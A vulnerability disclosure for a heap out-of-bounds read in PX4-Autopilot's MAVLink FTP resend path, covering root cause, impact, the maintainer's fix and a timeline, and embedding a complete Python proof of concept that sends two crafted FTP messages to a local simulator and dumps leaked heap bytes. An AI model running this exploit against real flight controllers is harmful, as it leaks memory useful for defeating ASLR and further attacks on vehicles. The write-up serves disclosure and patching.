# PX4-Autopilot MAVLink FTP: Heap Out-of-Bounds Read via Resend Path (Information Disclosure)

| | |
|---|---|
| **Affected project** | [PX4-Autopilot](https://github.com/PX4/PX4-Autopilot) |
| **Affected version** | master @ `7ff136a02086864b3c944a095f30b1830bf24e9c` (verified); code path is old and platform-independent |
| **Affected component** | `src/modules/mavlink/mavlink_ftp.cpp` / `mavlink_ftp.h` |
| **Issue** | [PX4/PX4-Autopilot#28347](https://github.com/PX4/PX4-Autopilot/issues/28347) |
| **Fix PR** | [PX4/PX4-Autopilot#28435](https://github.com/PX4/PX4-Autopilot/pull/28435) (by PX4 maintainer, `fixes #28347`) |
| **Class** | CWE-125 (Out-of-bounds Read) → information disclosure |
| **Reachability** | Default-on (FTP enabled by `mavlink start -x` / automatically on `/dev/ttyACM*`); unauthenticated MAVLink peer; 2 messages |
| **Status** | Confirmed by maintainer; fix in PR #28435 |

## Summary

`MavlinkFTP` caches the last reply in a **19-byte** buffer. When a MAVLink FTP client
resends a request with the previous sequence number, the server re-sends that cached
reply — but it does so by `reinterpret_cast`ing the 19-byte array to a full **254-byte**
`mavlink_file_transfer_protocol_t` and serializing the whole struct. The serializer reads
~235 bytes past the end of the buffer and transmits them to the peer: an unauthenticated
MAVLink client receives heap memory it should never see (adjacent `MavlinkFTP` /
`MavlinkReceiver` members — pointers and handles, useful for ASLR defeat).

## Background

To save RAM, `MavlinkFTP` does not cache full replies. The cache is declared as
(`mavlink_ftp.h:206`):

```cpp
uint8_t _last_reply[MAVLINK_MSG_ID_FILE_TRANSFER_PROTOCOL_LEN   // 254
                    - FIELD_PAYLOAD_LEN                          // 251
                    + sizeof(PayloadHeader)                      //  12
                    + sizeof(uint32_t)] = {};                    //   4  => 19 bytes
```

i.e. only the non-payload head of the message. When a reply is produced
(`_reply`, mavlink_ftp.cpp:302-305), exactly 19 bytes are `memcpy`ed into it.

## Root Cause

The resend branch in `_process_request` (mavlink_ftp.cpp:142-155) wants to replay the
cached reply, so it casts the small buffer to the full message type and hands it to the
MAVLink serializer:

```cpp
mavlink_file_transfer_protocol_t *last_reply =
    reinterpret_cast<mavlink_file_transfer_protocol_t *>(_last_reply);   // 19B -> 254B view
...
mavlink_msg_file_transfer_protocol_send_struct(_mavlink.get_channel(), last_reply);
```

`..._send_struct` serializes `sizeof(mavlink_file_transfer_protocol_t)` = 254 bytes, so it
reads `254 - 19 = 235` bytes past the end of `_last_reply`. The write side stores 19
bytes; the read side consumes 254 — the two sides of the cache never agreed on a length.

Triggering it takes two messages from any MAVLink peer:
1. any FTP request whose reply is small (e.g. `ResetSessions` — `payload->size <= 4`
   fills only the cached tail), then
2. the *same request resent with the same seq*: `payload->seq_number + 1` equals the
   cached reply's seq (replies use `req_seq + 1`), which is the resend condition.

## Evidence

Self-contained PoC (starts a `px4_sitl_default` instance, acts as an unauthenticated UDP
peer on port 18570, sends request + resend, dumps the 235 bytes after the cached prefix):

```
[round 0] first reply seq=501 opcode=0x80 size=0 (19-byte reply now cached)
[round 0] resent reply: 235 bytes past the cached prefix, 7 non-zero bytes:
  0000: 00 00 00 00 00 00 00 00 00 00 00 00 70 0b 00 24 0c 78 00 ...
  0032: 00 00 00 00 00 00 00 00 00 00 00 00 ff ff 00 ...
[round 1] (after restarting the process)
  0000: ... 70 0b 00 b8 16 74 00 ... ff ff 00 ...

[+] VULNERABILITY REPRODUCED: the resent reply returns heap memory beyond the
    19-byte _last_reply buffer
```

The non-zero bytes beyond the cached prefix change **across process restarts**
(`24 0c 78` vs `b8 16 74`) — the signature of live heap pointers, i.e. leaked
ASLR-relevant data rather than static content.

The bytes come from whatever follows `_last_reply` in the `MavlinkFTP` object
(`_our_errno`, then `MavlinkReceiver` members: a `Mavlink&` reference, `orb_advert_t`
handles, heap pointers).

## Reproduction

```bash
make px4_sitl_default
python3 poc1_ftp_resend_oob_read.py /path/to/PX4-Autopilot/build/px4_sitl_default
```

Requirements: `pymavlink`. The script prints `[+] VULNERABILITY REPRODUCED ...` on success.
(PoC attached to issue #28347.)

## Impact

* **Boundary crossed**: network peer → flight-controller heap memory contents.
* Any MAVLink link participant (telemetry radio, USB, companion computer) can read a
  235-byte window of heap memory without authentication; FTP is enabled by default.
* Leaked heap pointers facilitate follow-up memory-corruption exploitation (ASLR defeat).

## Fix

The fix in PR #28435 copies the cached tail into a full, stack-allocated
`ftp_req` message before serialization (`memcpy(ftp_req, _last_reply, sizeof(_last_reply))`
then `send_struct(.., ftp_req)`), so only initialized bytes are transmitted — the correct
direction: make the read side use the same length as the write side.

## Timeline

| Date (UTC) | Event |
|---|---|
| 2026-08-22/23 | Found during an authorized multi-agent CodeQL audit (evidence-gated pipeline, independent verification); reproduced locally |
| 2026-08-23 05:19 | Issue [#28347](https://github.com/PX4/PX4-Autopilot/issues/28347) filed with PoC |
| 2026-08-28 | Third-party fix attempt [#28424](https://github.com/PX4/PX4-Autopilot/pull/28424) closed by maintainer |
| 2026-08-28 21:46 | Maintainer fix PR [#28435](https://github.com/PX4/PX4-Autopilot/pull/28435) opened (`fixes #28347`, with regression tests) |

## PoC

<details>
<summary>poc1_ftp_resend_oob_read.py (self-contained; pymavlink only)</summary>

```python
#!/usr/bin/env python3
"""
PoC 1 — MAVLink FTP resend path heap out-of-bounds read (information disclosure)
Target: PX4-Autopilot (verified on commit 7ff136a0, px4_sitl_default build)

Vulnerability chain (all done by this script, no PX4 source modification):
  * An unauthenticated MAVLink peer (script acts as one, UDP 127.0.0.1:18570)
  * sends any small FTP request (ResetSessions) — the reply is cached in
    _last_reply, which holds only 19 bytes (mavlink_ftp.h:206:
    254 - 251 + sizeof(PayloadHeader)=12 + 4 = 19)
  * then RESENDS the same request with the same seq — _process_request
    (mavlink_ftp.cpp:146-155) detects payload->seq_number + 1 == last seq and
    re-sends the cached reply via mavlink_msg_file_transfer_protocol_send_struct,
    after reinterpret_cast'ing the 19-byte array to a full 254-byte
    mavlink_file_transfer_protocol_t — reading ~235 bytes past the end of
    _last_reply (heap OOB read) and transmitting them to the attacker.

Success criteria: the resent reply contains non-zero bytes beyond the 19-byte
cached prefix (offset >= 16 in the response payload), i.e. heap memory that was
never part of the reply. Heap pointers observed in practice vary across runs.

Usage:  python3 poc1_ftp_resend_oob_read.py [path-to-px4-binary rcS]
Requires: pymavlink (pip install pymavlink), a POSIX/SITL build of PX4.
"""
import subprocess
import sys
import time
from pathlib import Path

from pymavlink import mavutil
from pymavlink.dialects.v20 import common as mavlink2

PX4_BUILD = sys.argv[1] if len(sys.argv) > 1 else \
    '/home/iot/audit-targets/PX4-Autopilot/build/px4_sitl_default'
LOG = '/tmp/px4-poc1.log'

CMD_NONE = 0
CMD_RESET_SESSIONS = 2


def ftp_payload(seq: int, opcode: int, data: bytes = b'') -> bytes:
    """251-byte FILE_TRANSFER_PROTOCOL payload: PayloadHeader(12) + data."""
    hdr = bytes([seq & 0xFF, (seq >> 8) & 0xFF, 0, opcode, 0, 0, 0, 0, 0, 0, 0, 0])
    body = (hdr + data)[:251]
    return body + b'\x00' * (251 - len(body))


def hexdump(b: bytes, width: int = 32) -> str:
    return '\n'.join(f"  {i:04d}: " + ' '.join(f'{x:02x}' for x in b[i:i + width])
                     for i in range(0, len(b), width))


def start_px4() -> bool:
    subprocess.run(['pkill', '-9', '-f', 'bin/px4'], capture_output=True)
    time.sleep(1)
    subprocess.run(['rm', '-rf', '/tmp/px4-0'], capture_output=True)
    build = Path(PX4_BUILD)
    keepalive = subprocess.Popen(['tail', '-f', '/dev/null'], stdout=subprocess.PIPE)
    proc = subprocess.Popen(['./bin/px4', 'etc/init.d-posix/rcS'], cwd=build,
                            stdin=keepalive.stdout,
                            stdout=open(LOG, 'w'), stderr=subprocess.STDOUT)
    for _ in range(15):
        time.sleep(1)
        if 'Startup script returned' in open(LOG, errors='ignore').read():
            return True
    print('[-] px4 did not finish startup, see ' + LOG)
    return False


def main() -> int:
    print('[1/3] Starting PX4 SITL instance...')
    if not start_px4():
        return 1
    print('      FTP is enabled by default on all MAVLink links (mavlink start -x)')

    mav = mavutil.mavlink_connection('udpout:127.0.0.1:18570',
                                     source_system=255, source_component=190)
    mav.mav.heartbeat_send(mavlink2.MAV_TYPE_GCS, mavlink2.MAV_AUTOPILOT_INVALID, 0, 0, 2)
    hb = mav.recv_match(type='HEARTBEAT', blocking=True, timeout=15)
    if hb is None:
        print('[-] no heartbeat')
        return 1
    print(f'[2/3] Link established (sysid={hb.get_srcSystem()}, unauthenticated)')

    leaks = []
    for rnd in range(2):
        seq = 500 + rnd * 10
        # Step 1: any small FTP request -> reply cached (only 19 bytes kept)
        mav.mav.file_transfer_protocol_send(0, hb.get_srcSystem(), 1,
                                            ftp_payload(seq, CMD_RESET_SESSIONS))
        rsp = mav.recv_match(type='FILE_TRANSFER_PROTOCOL', blocking=True, timeout=8)
        if rsp is None:
            print('[-] no reply to first request')
            return 1
        p1 = bytes(rsp.payload)
        print(f'[round {rnd}] first reply seq={p1[0] | p1[1] << 8} opcode=0x{p1[3]:02x} '
              f'(19-byte reply now cached in _last_reply)')

        time.sleep(0.3)
        # Step 2: RESEND same seq -> resend branch serializes a 254-byte struct
        #         from the 19-byte buffer => ~235 bytes of heap OOB read
        mav.mav.file_transfer_protocol_send(0, hb.get_srcSystem(), 1,
                                            ftp_payload(seq, CMD_RESET_SESSIONS))
        rsp = mav.recv_match(type='FILE_TRANSFER_PROTOCOL', blocking=True, timeout=8)
        if rsp is None:
            print('[-] no reply to resent request')
            return 1
        p2 = bytes(rsp.payload)
        leaked = p2[16:251]          # beyond the cached 19-byte prefix
        nonzero = sum(1 for x in leaked if x != 0)
        leaks.append(leaked)
        print(f'[round {rnd}] resent reply: {len(leaked)} bytes past the cached prefix, '
              f'{nonzero} non-zero bytes:')
        print(hexdump(leaked[:96]))

    subprocess.run(['pkill', '-9', '-f', 'bin/px4'], capture_output=True)
    print('[3/3] px4 stopped')

    a, b = leaks
    print(f'[*] identical across rounds: {a == b}')
    print(f'[*] non-zero bytes: round0={sum(1 for x in a if x)} round1={sum(1 for x in b if x)}')
    if any(x for x in a) or any(x for x in b):
        print('[+] VULNERABILITY REPRODUCED: the resent reply returns heap memory '
              'beyond the 19-byte _last_reply buffer (OOB read, information disclosure)')
        return 0
    print('[-] leaked bytes all zero (heap layout coincidence) — retry on a fresh instance')
    return 1


if __name__ == '__main__':
    sys.exit(main())
```

</details>

## References

* Issue: https://github.com/PX4/PX4-Autopilot/issues/28347
* Fix PR: https://github.com/PX4/PX4-Autopilot/pull/28435
* PoC: `poc1_ftp_resend_oob_read.py` (embedded above and attached to the issue)
